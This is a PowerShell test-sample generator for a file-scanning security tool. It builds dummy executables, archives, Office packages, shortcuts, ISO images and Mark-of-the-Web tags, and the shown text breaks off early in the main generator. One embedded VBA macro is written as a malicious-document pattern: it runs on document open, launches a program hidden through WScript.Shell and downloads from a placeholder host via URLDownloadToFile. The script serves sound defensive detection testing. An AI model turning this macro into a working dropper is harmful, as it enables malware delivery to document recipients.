# gen-independent.ps1 - independent positive samples for check-file (Windows PowerShell 5.1, pure ASCII).
#
# Written only from the rule documents (rules/file-rules.json, rules/lists/risky-extensions.json,
# 03-features 5.1 and 15.1). It does not share code with the rule author's generators.
#
# Usage (dot-source, then call):
#   . tests\samples\file\gen-independent.ps1
#   $samples = New-PcgFileSamplesIndependent -Dir $someTempFolder
#   ... run the harness ...
#   Close-PcgFileSamplesIndependentLocks     # releases the lock held for the F-GEN-01 locked-file sample
#
# Each returned item:
#   @{ id; file; expect_rule; expect_min_verdict; author = 'independent'; options = @{ } }
#   options keys: requires_python (bool), watch_dir (bool), MaxReadBytes (long)
#
# Safety: every file is a harmless dummy, nothing is executed, nothing is written outside $Dir.
# Risky-looking script text is assembled from fragments at run time and only uses example.com,
# .test and .invalid hosts. EICAR is never written (F-TEST-01 is not covered here).
# Non-ASCII characters are built with [char]0x.... only.

$script:PcgInSeq = 0
$script:PcgInCrcTable = $null
$script:PcgInHeld = New-Object System.Collections.ArrayList

# ---------------------------------------------------------------------------
# small byte helpers
# ---------------------------------------------------------------------------

function PcgInW16 {
    param($S, [long]$V)
    $b = [BitConverter]::GetBytes([uint16]($V -band 0xFFFFL))
    $S.Write($b, 0, 2)
}

function PcgInW32 {
    param($S, [long]$V)
    $b = [BitConverter]::GetBytes([uint32]($V -band 0xFFFFFFFFL))
    $S.Write($b, 0, 4)
}

function PcgInWB {
    param($S, [byte[]]$B)
    if ($B.Length -gt 0) { $S.Write($B, 0, $B.Length) }
}

function PcgInB32 {
    param([long]$V)
    return ,([BitConverter]::GetBytes([uint32]($V -band 0xFFFFFFFFL)))
}

function PcgInB16 {
    param([long]$V)
    return ,([BitConverter]::GetBytes([uint16]($V -band 0xFFFFL)))
}

function PcgInWriteText {
    param([string]$Path, [string]$Text)
    [System.IO.File]::WriteAllBytes($Path, [System.Text.Encoding]::ASCII.GetBytes($Text))
}

function PcgInWriteBytes {
    param([string]$Path, [byte[]]$Bytes)
    [System.IO.File]::WriteAllBytes($Path, $Bytes)
}

function PcgInAdd {
    param($List, [string]$File, [string]$Rule, [string]$Verdict, [hashtable]$Options)
    $script:PcgInSeq++
    if ($null -eq $Options) { $Options = @{ } }
    [void]$List.Add(@{
        id                 = ('P-IN-{0:000}' -f $script:PcgInSeq)
        file               = $File
        expect_rule        = $Rule
        expect_min_verdict = $Verdict
        author             = 'independent'
        options            = $Options
    })
}

function Get-PcgInCrc32 {
    param([byte[]]$Bytes)
    if ($null -eq $script:PcgInCrcTable) {
        $t = New-Object 'long[]' 256
        for ($n = 0; $n -lt 256; $n++) {
            $c = [long]$n
            for ($k = 0; $k -lt 8; $k++) {
                if (($c -band 1) -eq 1) { $c = 3988292384L -bxor ($c -shr 1) } else { $c = $c -shr 1 }
            }
            $t[$n] = $c
        }
        $script:PcgInCrcTable = $t
    }
    $tbl = $script:PcgInCrcTable
    $crc = 4294967295L
    foreach ($b in $Bytes) {
        $crc = $tbl[($crc -bxor $b) -band 255] -bxor ($crc -shr 8)
    }
    return ($crc -bxor 4294967295L)
}

# ---------------------------------------------------------------------------
# PE stub (never runnable in any useful way, only the headers matter)
# ---------------------------------------------------------------------------

function PcgInSet32 {
    param([byte[]]$Buf, [int]$Off, [long]$V)
    $b = [BitConverter]::GetBytes([uint32]($V -band 0xFFFFFFFFL))
    for ($i = 0; $i -lt 4; $i++) { $Buf[$Off + $i] = $b[$i] }
}

function New-PcgInPeBytes {
    $b = New-Object byte[] 1024
    $b[0] = 0x4D; $b[1] = 0x5A
    $b[0x3C] = 0x80
    $b[0x80] = 0x50; $b[0x81] = 0x45
    $b[0x84] = 0x4C; $b[0x85] = 0x01
    $b[0x86] = 1
    $b[0x94] = 0xE0
    $b[0x96] = 0x02; $b[0x97] = 0x01
    $b[0x98] = 0x0B; $b[0x99] = 0x01
    PcgInSet32 $b 0xA8 0x1000
    PcgInSet32 $b 0xB4 0x400000
    PcgInSet32 $b 0xB8 0x1000
    PcgInSet32 $b 0xBC 0x200
    $b[0xC8] = 4
    PcgInSet32 $b 0xD0 0x2000
    PcgInSet32 $b 0xD4 0x200
    $b[0xDC] = 3
    PcgInSet32 $b 0xF4 16
    $sec = 0x178
    $name = [System.Text.Encoding]::ASCII.GetBytes('.text')
    for ($i = 0; $i -lt $name.Length; $i++) { $b[$sec + $i] = $name[$i] }
    PcgInSet32 $b ($sec + 8) 0x200
    PcgInSet32 $b ($sec + 12) 0x1000
    PcgInSet32 $b ($sec + 16) 0x200
    PcgInSet32 $b ($sec + 20) 0x200
    PcgInSet32 $b ($sec + 36) 0x60000020
    $b[0x200] = 0xC3
    return ,$b
}

# ---------------------------------------------------------------------------
# hand-built zip (central directory fully under our control)
# entry keys: name (string), data (byte[]), method (0|8), flags, usize, crc
# ---------------------------------------------------------------------------

function New-PcgInRawZip {
    param([string]$Path, [object[]]$Entries)
    $ms = New-Object System.IO.MemoryStream
    $cd = New-Object System.IO.MemoryStream
    $enc = New-Object System.Text.UTF8Encoding($false)
    $count = 0
    foreach ($e in $Entries) {
        $nameBytes = $enc.GetBytes([string]$e.name)
        $data = [byte[]]$e.data
        $method = 0
        if ($e.ContainsKey('method')) { $method = [int]$e.method }
        $flags = 0
        if ($e.ContainsKey('flags')) { $flags = [int]$e.flags }
        $ascii = $true
        foreach ($nb in $nameBytes) { if ($nb -gt 127) { $ascii = $false; break } }
        if (-not $ascii) { $flags = $flags -bor 0x0800 }
        $usize = [long]$data.Length
        if ($e.ContainsKey('usize')) { $usize = [long]$e.usize }
        if ($e.ContainsKey('crc')) { $crc = [long]$e.crc } else { $crc = Get-PcgInCrc32 -Bytes $data }
        $offset = [long]$ms.Position

        PcgInW32 $ms 0x04034B50
        PcgInW16 $ms 20
        PcgInW16 $ms $flags
        PcgInW16 $ms $method
        PcgInW16 $ms 0
        PcgInW16 $ms 0x5821
        PcgInW32 $ms $crc
        PcgInW32 $ms $data.Length
        PcgInW32 $ms $usize
        PcgInW16 $ms $nameBytes.Length
        PcgInW16 $ms 0
        PcgInWB $ms $nameBytes
        PcgInWB $ms $data

        PcgInW32 $cd 0x02014B50
        PcgInW16 $cd 20
        PcgInW16 $cd 20
        PcgInW16 $cd $flags
        PcgInW16 $cd $method
        PcgInW16 $cd 0
        PcgInW16 $cd 0x5821
        PcgInW32 $cd $crc
        PcgInW32 $cd $data.Length
        PcgInW32 $cd $usize
        PcgInW16 $cd $nameBytes.Length
        PcgInW16 $cd 0
        PcgInW16 $cd 0
        PcgInW16 $cd 0
        PcgInW16 $cd 0
        PcgInW32 $cd 0
        PcgInW32 $cd $offset
        PcgInWB $cd $nameBytes
        $count++
    }
    $cdOffset = [long]$ms.Position
    $cdBytes = $cd.ToArray()
    PcgInWB $ms $cdBytes
    PcgInW32 $ms 0x06054B50
    PcgInW16 $ms 0
    PcgInW16 $ms 0
    PcgInW16 $ms $count
    PcgInW16 $ms $count
    PcgInW32 $ms $cdBytes.Length
    PcgInW32 $ms $cdOffset
    PcgInW16 $ms 0
    [System.IO.File]::WriteAllBytes($Path, $ms.ToArray())
}

function PcgInEntry {
    param([string]$Name, [string]$Text)
    return @{ name = $Name; data = [System.Text.Encoding]::ASCII.GetBytes($Text) }
}

# many empty entries, built from templates so 20000+ names stay fast
function New-PcgInBigZip {
    param([string]$Path, [int]$Count)
    $nameLen = 10
    $locLen = 30 + $nameLen
    $cenLen = 46 + $nameLen
    $loc = New-Object byte[] ($locLen * $Count)
    $cen = New-Object byte[] ($cenLen * $Count)
    $lt = New-Object System.IO.MemoryStream
    PcgInW32 $lt 0x04034B50; PcgInW16 $lt 20; PcgInW16 $lt 0; PcgInW16 $lt 0; PcgInW16 $lt 0; PcgInW16 $lt 0x5821
    PcgInW32 $lt 0; PcgInW32 $lt 0; PcgInW32 $lt 0; PcgInW16 $lt $nameLen; PcgInW16 $lt 0
    $locTpl = $lt.ToArray()
    $ct = New-Object System.IO.MemoryStream
    PcgInW32 $ct 0x02014B50; PcgInW16 $ct 20; PcgInW16 $ct 20; PcgInW16 $ct 0; PcgInW16 $ct 0; PcgInW16 $ct 0; PcgInW16 $ct 0x5821
    PcgInW32 $ct 0; PcgInW32 $ct 0; PcgInW32 $ct 0; PcgInW16 $ct $nameLen; PcgInW16 $ct 0; PcgInW16 $ct 0; PcgInW16 $ct 0; PcgInW16 $ct 0
    PcgInW32 $ct 0; PcgInW32 $ct 0
    $cenTpl = $ct.ToArray()
    for ($i = 0; $i -lt $Count; $i++) {
        $nb = [System.Text.Encoding]::ASCII.GetBytes(('f{0:00000}.txt' -f $i))
        [Buffer]::BlockCopy($locTpl, 0, $loc, $locLen * $i, 30)
        [Buffer]::BlockCopy($nb, 0, $loc, ($locLen * $i) + 30, $nameLen)
        [Buffer]::BlockCopy($cenTpl, 0, $cen, $cenLen * $i, 46)
        $off = [BitConverter]::GetBytes([uint32]($locLen * $i))
        [Buffer]::BlockCopy($off, 0, $cen, ($cenLen * $i) + 42, 4)
        [Buffer]::BlockCopy($nb, 0, $cen, ($cenLen * $i) + 46, $nameLen)
    }
    $ms = New-Object System.IO.MemoryStream
    PcgInWB $ms $loc
    $cdOffset = [long]$ms.Position
    PcgInWB $ms $cen
    PcgInW32 $ms 0x06054B50
    PcgInW16 $ms 0
    PcgInW16 $ms 0
    PcgInW16 $ms $Count
    PcgInW16 $ms $Count
    PcgInW32 $ms $cen.Length
    PcgInW32 $ms $cdOffset
    PcgInW16 $ms 0
    [System.IO.File]::WriteAllBytes($Path, $ms.ToArray())
}

# ---------------------------------------------------------------------------
# minimal OOXML packages (stored zip entries)
# ---------------------------------------------------------------------------

function New-PcgInOoxml {
    param([string]$Path, [string]$Kind, [object[]]$Extra)
    $mainPart = 'word/document.xml'
    $mainType = 'application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml'
    $rootTag = 'w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
    $rootEnd = 'w:document'
    if ($Kind -eq 'xl') {
        $mainPart = 'xl/workbook.xml'
        $mainType = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml'
        $rootTag = 'workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'
        $rootEnd = 'workbook'
    } elseif ($Kind -eq 'ppt') {
        $mainPart = 'ppt/presentation.xml'
        $mainType = 'application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml'
        $rootTag = 'p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"'
        $rootEnd = 'p:presentation'
    }
    $xml = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    $ct = $xml + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>' +
        '<Override PartName="/' + $mainPart + '" ContentType="' + $mainType + '"/></Types>'
    $rels = $xml + '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="' + $mainPart + '"/></Relationships>'
    $main = $xml + '<' + $rootTag + '><!-- dummy sample body --></' + $rootEnd + '>'
    $entries = New-Object System.Collections.ArrayList
    [void]$entries.Add((PcgInEntry '[Content_Types].xml' $ct))
    [void]$entries.Add((PcgInEntry '_rels/.rels' $rels))
    [void]$entries.Add((PcgInEntry $mainPart $main))
    if ($Extra) { foreach ($x in $Extra) { [void]$entries.Add($x) } }
    New-PcgInRawZip -Path $Path -Entries $entries.ToArray()
}

# ---------------------------------------------------------------------------
# Shell Link (MS-SHLLINK) builder: header + optional LinkInfo + StringData
# ---------------------------------------------------------------------------

function PcgInWStr {
    param($S, [string]$Text)
    PcgInW16 $S $Text.Length
    PcgInWB $S ([System.Text.Encoding]::Unicode.GetBytes($Text))
}

function New-PcgInLnkBytes {
    param([string]$LocalTarget, [string]$Relative, [string]$Arguments, [string]$Name)
    $flags = 0x80
    if ($LocalTarget) { $flags = $flags -bor 0x2 }
    if ($Name) { $flags = $flags -bor 0x4 }
    if ($Relative) { $flags = $flags -bor 0x8 }
    if ($Arguments) { $flags = $flags -bor 0x20 }
    $ms = New-Object System.IO.MemoryStream
    PcgInW32 $ms 0x4C
    PcgInWB $ms ([byte[]](0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46))
    PcgInW32 $ms $flags
    PcgInW32 $ms 0x20
    PcgInWB $ms (New-Object byte[] 24)
    PcgInW32 $ms 0
    PcgInW32 $ms 0
    PcgInW32 $ms 1
    PcgInW16 $ms 0
    PcgInW16 $ms 0
    PcgInW32 $ms 0
    PcgInW32 $ms 0
    if ($LocalTarget) {
        $base = [System.Text.Encoding]::ASCII.GetBytes($LocalTarget)
        $volSize = 17
        $volOff = 28
        $baseOff = $volOff + $volSize
        $sufOff = $baseOff + $base.Length + 1
        $total = $sufOff + 1
        PcgInW32 $ms $total
        PcgInW32 $ms 28
        PcgInW32 $ms 1
        PcgInW32 $ms $volOff
        PcgInW32 $ms $baseOff
        PcgInW32 $ms 0
        PcgInW32 $ms $sufOff
        PcgInW32 $ms $volSize
        PcgInW32 $ms 3
        PcgInW32 $ms 0x1234ABCD
        PcgInW32 $ms 16
        $ms.WriteByte(0)
        PcgInWB $ms $base
        $ms.WriteByte(0)
        $ms.WriteByte(0)
    }
    if ($Name) { PcgInWStr $ms $Name }
    if ($Relative) { PcgInWStr $ms $Relative }
    if ($Arguments) { PcgInWStr $ms $Arguments }
    PcgInW32 $ms 0
    return ,($ms.ToArray())
}

# ---------------------------------------------------------------------------
# VBA project (OLE compound file with MS-OVBA streams), for F-OFF-03
# ---------------------------------------------------------------------------

function ConvertTo-PcgInOvbaContainer {
    # literal-only compression, one chunk (data must stay under 3600 bytes)
    param([byte[]]$Data)
    if ($Data.Length -ge 3600) { throw 'module source too long for the single-chunk writer' }
    $chunk = New-Object System.IO.MemoryStream
    $i = 0
    while ($i -lt $Data.Length) {
        $take = [Math]::Min(8, $Data.Length - $i)
        $chunk.WriteByte(0)
        $chunk.Write($Data, $i, $take)
        $i += $take
    }
    $ms = New-Object System.IO.MemoryStream
    $ms.WriteByte(1)
    $size = $chunk.Length + 2
    PcgInW16 $ms (($size - 3) -bor 0xB000)
    PcgInWB $ms ($chunk.ToArray())
    return ,($ms.ToArray())
}

function PcgInVbaRec {
    param([int]$Id, [byte[]]$Data)
    $ms = New-Object System.IO.MemoryStream
    PcgInW16 $ms $Id
    PcgInW32 $ms $Data.Length
    PcgInWB $ms $Data
    return ,($ms.ToArray())
}

function New-PcgInVbaDirStream {
    param([string]$ModuleName)
    $a = [System.Text.Encoding]::ASCII
    $u = [System.Text.Encoding]::Unicode
    $empty = [byte[]]@()
    $d = New-Object System.IO.MemoryStream
    PcgInWB $d (PcgInVbaRec 0x0001 (PcgInB32 1))
    PcgInWB $d (PcgInVbaRec 0x0002 (PcgInB32 0x409))
    PcgInWB $d (PcgInVbaRec 0x0014 (PcgInB32 0x409))
    PcgInWB $d (PcgInVbaRec 0x0003 (PcgInB16 1252))
    PcgInWB $d (PcgInVbaRec 0x0004 ($a.GetBytes('VBAProject')))
    PcgInWB $d (PcgInVbaRec 0x0005 $empty)
    PcgInWB $d (PcgInVbaRec 0x0040 $empty)
    PcgInWB $d (PcgInVbaRec 0x0006 $empty)
    PcgInWB $d (PcgInVbaRec 0x003D $empty)
    PcgInWB $d (PcgInVbaRec 0x0007 (PcgInB32 0))
    PcgInWB $d (PcgInVbaRec 0x0008 (PcgInB32 0))
    PcgInW16 $d 0x0009
    PcgInW32 $d 4
    PcgInW32 $d 1
    PcgInW16 $d 0
    PcgInWB $d (PcgInVbaRec 0x000C $empty)
    PcgInWB $d (PcgInVbaRec 0x003C $empty)
    PcgInWB $d (PcgInVbaRec 0x000F (PcgInB16 1))
    PcgInWB $d (PcgInVbaRec 0x0013 (PcgInB16 0xFFFF))
    PcgInWB $d (PcgInVbaRec 0x0019 ($a.GetBytes($ModuleName)))
    PcgInWB $d (PcgInVbaRec 0x0047 ($u.GetBytes($ModuleName)))
    PcgInWB $d (PcgInVbaRec 0x001A ($a.GetBytes($ModuleName)))
    PcgInWB $d (PcgInVbaRec 0x0032 ($u.GetBytes($ModuleName)))
    PcgInWB $d (PcgInVbaRec 0x001C $empty)
    PcgInWB $d (PcgInVbaRec 0x0048 $empty)
    PcgInWB $d (PcgInVbaRec 0x0031 (PcgInB32 0))
    PcgInWB $d (PcgInVbaRec 0x001E (PcgInB32 0))
    PcgInWB $d (PcgInVbaRec 0x002C (PcgInB16 0xFFFF))
    PcgInWB $d (PcgInVbaRec 0x0022 $empty)
    PcgInWB $d (PcgInVbaRec 0x002B $empty)
    PcgInWB $d (PcgInVbaRec 0x0010 $empty)
    return ,($d.ToArray())
}

function PcgInBuildTree {
    param([int]$Lo, [int]$Hi, [long[]]$L, [long[]]$R)
    if ($Lo -gt $Hi) { return 4294967295L }
    $mid = [int][Math]::Floor(($Lo + $Hi) / 2)
    $L[$mid] = PcgInBuildTree $Lo ($mid - 1) $L $R
    $R[$mid] = PcgInBuildTree ($mid + 1) $Hi $L $R
    return [long](2 + $mid)
}

function PcgInDirEntry {
    param($S, [string]$Name, [int]$Type, [long]$Left, [long]$Right, [long]$Child, [long]$Start, [long]$Size)
    $nb = New-Object byte[] 64
    $raw = [System.Text.Encoding]::Unicode.GetBytes($Name)
    [Buffer]::BlockCopy($raw, 0, $nb, 0, $raw.Length)
    PcgInWB $S $nb
    PcgInW16 $S ($raw.Length + 2)
    $S.WriteByte([byte]$Type)
    $S.WriteByte(1)
    PcgInW32 $S $Left
    PcgInW32 $S $Right
    PcgInW32 $S $Child
    PcgInWB $S (New-Object byte[] 16)
    PcgInW32 $S 0
    PcgInWB $S (New-Object byte[] 16)
    PcgInW32 $S $Start
    PcgInW32 $S $Size
    PcgInW32 $S 0
}

# Root -> storage -> streams (all streams must be under 4096 bytes: they go to the mini stream).
function New-PcgInCfbBytes {
    param([string]$StorageName, [object[]]$Streams)
    $NOSTREAM = 4294967295L
    $ENDCHAIN = 4294967294L
    $FATSECT = 4294967293L

    # order streams the way a directory tree compares names: length first, then upper-case ordinal
    $order = New-Object System.Collections.ArrayList
    foreach ($s in $Streams) { [void]$order.Add($s) }
    for ($i = 0; $i -lt $order.Count; $i++) {
        for ($j = 0; $j -lt ($order.Count - 1 - $i); $j++) {
            $x = $order[$j].name
            $y = $order[$j + 1].name
            $swap = $false
            if ($x.Length -gt $y.Length) { $swap = $true }
            elseif ($x.Length -eq $y.Length) {
                if ([string]::CompareOrdinal($x.ToUpperInvariant(), $y.ToUpperInvariant()) -gt 0) { $swap = $true }
            }
            if ($swap) { $tmp = $order[$j]; $order[$j] = $order[$j + 1]; $order[$j + 1] = $tmp }
        }
    }
    $n = $order.Count
    $left = New-Object 'long[]' $n
    $right = New-Object 'long[]' $n
    for ($i = 0; $i -lt $n; $i++) { $left[$i] = $NOSTREAM; $right[$i] = $NOSTREAM }
    $treeRoot = PcgInBuildTree 0 ($n - 1) $left $right

    # mini stream + mini FAT
    $mini = New-Object System.IO.MemoryStream
    $miniFat = New-Object System.Collections.ArrayList
    $starts = New-Object 'long[]' $n
    for ($i = 0; $i -lt $n; $i++) {
        $data = [byte[]]$order[$i].data
        if ($data.Length -ge 4096) { throw 'stream too large for this writer' }
        $cnt = [int][Math]::Ceiling($data.Length / 64.0)
        if ($cnt -eq 0) { $starts[$i] = $ENDCHAIN; continue }
        $starts[$i] = $miniFat.Count
        PcgInWB $mini $data
        $pad = ($cnt * 64) - $data.Length
        if ($pad -gt 0) { PcgInWB $mini (New-Object byte[] $pad) }
        for ($k = 0; $k -lt $cnt; $k++) {
            if ($k -eq ($cnt - 1)) { [void]$miniFat.Add($ENDCHAIN) } else { [void]$miniFat.Add([long]($miniFat.Count + 1)) }
        }
    }
    $miniBytes = $mini.ToArray()
    $miniSecs = [int][Math]::Ceiling($miniBytes.Length / 512.0)
    $miniFatSecs = [int][Math]::Ceiling(($miniFat.Count * 4) / 512.0)
    $entryCount = 2 + $n
    $dirSecs = [int][Math]::Ceiling($entryCount / 4.0)
    $miniStart = 0
    $miniFatStart = $miniSecs
    $dirStart = $miniSecs + $miniFatSecs
    $fatSector = $dirStart + $dirSecs
    $totalSecs = $fatSector + 1
    if ($totalSecs -gt 128) { throw 'file too large for the one-FAT writer' }

    $fat = New-Object 'long[]' 128
    for ($i = 0; $i -lt 128; $i++) { $fat[$i] = $NOSTREAM }
    for ($i = 0; $i -lt $miniSecs; $i++) { if ($i -eq ($miniSecs - 1)) { $fat[$miniStart + $i] = $ENDCHAIN } else { $fat[$miniStart + $i] = $miniStart + $i + 1 } }
    for ($i = 0; $i -lt $miniFatSecs; $i++) { if ($i -eq ($miniFatSecs - 1)) { $fat[$miniFatStart + $i] = $ENDCHAIN } else { $fat[$miniFatStart + $i] = $miniFatStart + $i + 1 } }
    for ($i = 0; $i -lt $dirSecs; $i++) { if ($i -eq ($dirSecs - 1)) { $fat[$dirStart + $i] = $ENDCHAIN } else { $fat[$dirStart + $i] = $dirStart + $i + 1 } }
    $fat[$fatSector] = $FATSECT

    $out = New-Object System.IO.MemoryStream
    # header
    PcgInWB $out ([byte[]](0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1))
    PcgInWB $out (New-Object byte[] 16)
    PcgInW16 $out 0x003E
    PcgInW16 $out 3
    PcgInW16 $out 0xFFFE
    PcgInW16 $out 9
    PcgInW16 $out 6
    PcgInWB $out (New-Object byte[] 6)
    PcgInW32 $out 0
    PcgInW32 $out 1
    PcgInW32 $out $dirStart
    PcgInW32 $out 0
    PcgInW32 $out 4096
    if ($miniFatSecs -gt 0) { PcgInW32 $out $miniFatStart } else { PcgInW32 $out $ENDCHAIN }
    PcgInW32 $out $miniFatSecs
    PcgInW32 $out $ENDCHAIN
    PcgInW32 $out 0
    PcgInW32 $out $fatSector
    for ($i = 1; $i -lt 109; $i++) { PcgInW32 $out $NOSTREAM }

    # mini stream container sectors
    $mpad = ($miniSecs * 512) - $miniBytes.Length
    PcgInWB $out $miniBytes
    if ($mpad -gt 0) { PcgInWB $out (New-Object byte[] $mpad) }
    # mini FAT sectors
    $mf = New-Object System.IO.MemoryStream
    foreach ($v in $miniFat) { PcgInW32 $mf $v }
    $mfBytes = $mf.ToArray()
    $mfPad = ($miniFatSecs * 512) - $mfBytes.Length
    PcgInWB $out $mfBytes
    if ($mfPad -gt 0) {
        $padBytes = New-Object byte[] $mfPad
        for ($i = 0; $i -lt $mfPad; $i++) { $padBytes[$i] = 0xFF }
        PcgInWB $out $padBytes
    }
    # directory sectors
    $dm = New-Object System.IO.MemoryStream
    $rootStart = $ENDCHAIN
    if ($miniSecs -gt 0) { $rootStart = $miniStart }
    PcgInDirEntry $dm 'Root Entry' 5 $NOSTREAM $NOSTREAM 1 $rootStart $miniBytes.Length
    PcgInDirEntry $dm $StorageName 1 $NOSTREAM $NOSTREAM $treeRoot 0 0
    for ($i = 0; $i -lt $n; $i++) {
        PcgInDirEntry $dm $order[$i].name 2 $left[$i] $right[$i] $NOSTREAM $starts[$i] ([long]([byte[]]$order[$i].data).Length)
    }
    $emptyEntries = ($dirSecs * 4) - $entryCount
    for ($i = 0; $i -lt $emptyEntries; $i++) {
        $blank = New-Object byte[] 128
        for ($k = 68; $k -lt 80; $k++) { $blank[$k] = 0xFF }
        PcgInWB $dm $blank
    }
    PcgInWB $out ($dm.ToArray())
    # FAT sector
    for ($i = 0; $i -lt 128; $i++) { PcgInW32 $out $fat[$i] }
    return ,($out.ToArray())
}

function New-PcgInVbaProjectBytes {
    $cr = "`r`n"
    $nl = [string][char]13 + [char]10
    $lines = @(
        'Attribute VB_Name = "ThisDocument"',
        'Attribute VB_Base = "1Normal.ThisDocument"',
        'Attribute VB_GlobalNameSpace = False',
        'Attribute VB_Creatable = False',
        'Attribute VB_PredeclaredId = True',
        'Attribute VB_Exposed = True',
        'Attribute VB_TemplateDerived = False',
        'Attribute VB_Customizable = True',
        ('Private Declare Function Fetch' + 'ToFile Lib "url' + 'mon" Alias "URLDown' + 'loadToFileA" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long'),
        'Private Sub Document_Open()',
        '    Dim sh As Object',
        '    Dim prog As String',
        '    Dim tag As String',
        '    tag = Chr(104) & Chr(105) & Chr(100) & Chr(101)',
        '    prog = "note" & "pad.exe"',
        ('    Set sh = CreateObject("WScript' + '.Shell")'),
        '    sh.Run prog, 0, False',
        '    FetchToFile 0, "https://example.test/probe/a.txt", "probe.txt", 0, 0',
        'End Sub'
    )
    $src = ($lines -join $cr) + $cr
    $srcBytes = [System.Text.Encoding]::ASCII.GetBytes($src)
    $dirStream = ConvertTo-PcgInOvbaContainer -Data (New-PcgInVbaDirStream -ModuleName 'ThisDocument')
    $modStream = ConvertTo-PcgInOvbaContainer -Data $srcBytes
    $proj = [byte[]](0xCC, 0x61, 0xFF, 0xFF, 0x00, 0x00, 0x00)
    $streams = @(
        @{ name = 'dir'; data = $dirStream },
        @{ name = 'ThisDocument'; data = $modStream },
        @{ name = '_VBA_PROJECT'; data = $proj }
    )
    return ,(New-PcgInCfbBytes -StorageName 'VBA' -Streams $streams)
}

# ---------------------------------------------------------------------------
# ISO images through the built-in IMAPI2FS COM object (test time only, no admin needed)
# ---------------------------------------------------------------------------

function Initialize-PcgInIsoWriter {
    if ('PcgInIsoWriter' -as [type]) { return }
    $src = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Runtime.InteropServices.ComTypes;
public static class PcgInIsoWriter {
    public static void Save(object comStream, string path) {
        IStream s = (IStream)comStream;
        System.Runtime.InteropServices.ComTypes.STATSTG st;
        s.Stat(out st, 1);
        long left = st.cbSize;
        byte[] buf = new byte[65536];
        IntPtr p = Marshal.AllocHGlobal(4);
        try {
            using (FileStream fs = File.Create(path)) {
                while (left > 0) {
                    int want = (int)Math.Min((long)buf.Length, left);
                    s.Read(buf, want, p);
                    int got = Marshal.ReadInt32(p);
                    if (got <= 0) { break; }
                    fs.Write(buf, 0, got);
                    left -= got;
                }
            }
        } finally { Marshal.FreeHGlobal(p); }
    }
}
'@
    Add-Type -TypeDefinition $src
}

function New-PcgInIso {
    param([string]$Path, [string]$Stage, [int]$FileSystems)
    Initialize-PcgInIsoWriter
    $img = New-Object -ComObject IMAPI2FS.MsftFileSystemImage
    $img.FileSystemsToCreate = $FileSystems
    $img.VolumeName = 'PCGINDEP'
    $img.Root.AddTree($Stage, $false)
    $res = $img.CreateResultImage()
    [PcgInIsoWriter]::Save($res.ImageStream, $Path)
}

# ---------------------------------------------------------------------------
# a Microsoft-signed binary with an embedded Authenticode signature, if this PC has one
# ---------------------------------------------------------------------------

function PcgInFindSigned {
    $dirs = New-Object System.Collections.ArrayList
    foreach ($base in @(${env:ProgramFiles(x86)}, $env:ProgramFiles)) {
        if ($base) {
            [void]$dirs.Add((Join-Path $base 'Microsoft\Edge\Application'))
            [void]$dirs.Add((Join-Path $base 'Windows Defender'))
            [void]$dirs.Add((Join-Path $base 'Microsoft OneDrive'))
        }
    }
    if ($env:LOCALAPPDATA) { [void]$dirs.Add((Join-Path $env:LOCALAPPDATA 'Microsoft\OneDrive')) }
    [void]$dirs.Add((Join-Path $env:SystemRoot 'System32'))
    $tested = 0
    foreach ($d in $dirs) {
        if (-not (Test-Path -LiteralPath $d)) { continue }
        $files = Get-ChildItem -LiteralPath $d -Filter '*.exe' -File -ErrorAction SilentlyContinue |
            Where-Object { $_.Length -lt 20MB -and $_.Length -gt 20KB } | Select-Object -First 12
        foreach ($f in $files) {
            if ($tested -ge 36) { return $null }
            $tested++
            $sig = Get-AuthenticodeSignature -LiteralPath $f.FullName -ErrorAction SilentlyContinue
            if ($sig -and ("$($sig.Status)" -eq 'Valid') -and ("$($sig.SignatureType)" -eq 'Authenticode')) { return $f.FullName }
        }
    }
    return $null
}

function Close-PcgFileSamplesIndependentLocks {
    foreach ($h in $script:PcgInHeld) { try { $h.Dispose() } catch { } }
    $script:PcgInHeld.Clear()
}

# ---------------------------------------------------------------------------
# the generator
# ---------------------------------------------------------------------------

function New-PcgFileSamplesIndependent {
    param([string]$Dir)

    $Dir = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Dir)
    [void](New-Item -ItemType Directory -Force -Path $Dir)
    $script:PcgInSeq = 0
    $list = New-Object System.Collections.ArrayList
    $cr = "`r`n"
    $ascii = [System.Text.Encoding]::ASCII
    $pe = New-PcgInPeBytes

    $RLO = [string][char]0x202E
    $LRO = [string][char]0x202D
    $RLE = [string][char]0x202B
    $RLI = [string][char]0x2067
    $LRI = [string][char]0x2066
    $NBSP = [string][char]0x00A0

    # ---- F-MOTW-01 ----------------------------------------------------------
    try {
        $f = Join-Path $Dir 'syllabus-week1.pdf'
        PcgInWriteText $f ('%PDF-1.4' + $cr + '1 0 obj' + $cr + '<< /Type /Catalog >>' + $cr + 'endobj' + $cr + '%%EOF' + $cr)
        Set-Content -LiteralPath $f -Stream Zone.Identifier -Value ('[ZoneTransfer]' + $cr + 'ZoneId=3' + $cr + 'HostUrl=https://example.com/files/syllabus-week1.pdf')
        PcgInAdd $list $f 'F-MOTW-01' 'info' @{ }
    } catch { Write-Warning ('MOTW-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'data-sheet.csv'
        PcgInWriteText $f ('id,name,score' + $cr + '1,sample,90' + $cr + '2,example,85' + $cr)
